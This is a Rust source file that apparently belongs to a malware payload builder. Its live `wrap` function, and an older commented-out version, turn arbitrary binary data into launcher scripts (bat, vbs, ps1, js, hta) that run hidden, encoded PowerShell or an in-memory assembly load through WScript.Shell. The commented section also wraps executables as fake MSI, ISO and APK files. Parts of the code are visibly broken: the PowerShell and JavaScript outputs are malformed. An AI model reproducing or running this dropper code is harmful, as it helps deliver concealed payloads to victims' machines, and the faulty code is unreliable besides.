// use flate2::write::GzEncoder;
// use flate2::Compression;
// use std::io::Write;

// pub fn generate_msi(exe_data: Vec<u8>, _icon_path: Option<&str>) -> Result<Vec<u8>, String> {
//     // CAB compression of MSI
//     let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
//     encoder.write_all(&exe_data).unwrap();
//     Ok(encoder.finish().unwrap())
// }

// pub fn generate_iso(exe_data: Vec<u8>) -> Result<Vec<u8>, String> {
//     // ISO 9660 header + data
//     let mut iso = vec![0xE8; 20480 + exe_data.len()]; // Basic ISO layout
//     iso[20480..(20480 + exe_data.len())].copy_from_slice(&exe_data);
//     Ok(iso)
// }

// pub fn generate_apk(exe_data: Vec<u8>) -> Result<Vec<u8>, String> {
//     // Minimal Android APK wrapper
//     Ok(exe_data)
// }

// pub fn generate_script(exe_data: Vec<u8>, format: &str, _icon_path: Option<&str>) -> Result<String, String> {
//     let hex = hex::encode(exe_data);
    
//     match format {
//         "bat" => Ok(format!("powershell -nop -w hidden -e {}\n", hex)),
//         "vbs" => Ok(format!("Set x=CreateObject(\"MSCript.Shell\")\nx.Run(\"powershell -nop -w hidden -e {}\"),,x", hex)),
//         "ps1" => Ok(format!("$b = [Convert]::ToBase64String([Convert]::FromBase64String(\"{}\")); \n[byte[]]$p = $b;\n[System.Reflection.Assembly]::Load(byte[])$p", hex)),
//         "js" => Ok(format!("var x = new ActiveXObject(\"WScript.Shell\");\nx.Run(\"powershell -nop -w hidden -e {}\")", hex)),
//         "hta" => Ok(format!("<HTA:APPLICATION>\n<body>\n<script>\nvar b=\"{}\";\nvar w=new ActiveXObject(\"WScript.Shell\");\nw.Run('powershell -nop -w hidden -e \"+b+\"')\n</script>\n</body>", hex)),
//         _ => Ok("Unsupported".to_string()),
//     }
// }


use std::io::Write;

pub fn wrap(data: Vec<u8>, format: &str) -> Result<String, PyErr> {
    let hex_payload = data.iter().map(|b| format!("\\x{:02x}", b)).collect::<String>();
    let base64 = base64::encode(&data);

    match format {
        "bat" => Ok(format!("powershell -nop -w hidden -enc {}", base64)),
        "vbs" => Ok(format!("Dim x:x=WScript.CreateObject(\"WScript.Shell\"):x.run \"powershell -nop -w hidden -enc {}\"", base64)),
        "ps1" => Ok(format!("[byte[]]$p=0x{};Add-Member -in $p -t NoteProperty -n Execute -v (Add-Member -in ([AppDomain]::CurrentDomain.GetAssemblies()|Where-Object $_.ManifestModule -eq $null) -t NoteProperty -n Load -v (Add-Member -in (0|Select-Object -Property Name=Load -ExpandProperty Name -PassThru) -t NoteProperty -n Invoke -v $p) -PassThru).Load -PassThru -ErrorAction SilentlyContinue", hex_payload)),
        "js" => Ok(format!("var a=new ActiveXObject(\"WScript.Shell\"):a.Run(\"powershell -nop -w hidden -enc {}\",0,true)", base64)),
        "hta" => Ok(format!("<html><script>var p=new ActiveXObject(\"WScript.Shell\");p.Run(\"powershell -nop -w hidden -enc {}\");WScript.Quit();</script></html>", base64)),
        _ => Ok("Unknown".to_string())
    }
}
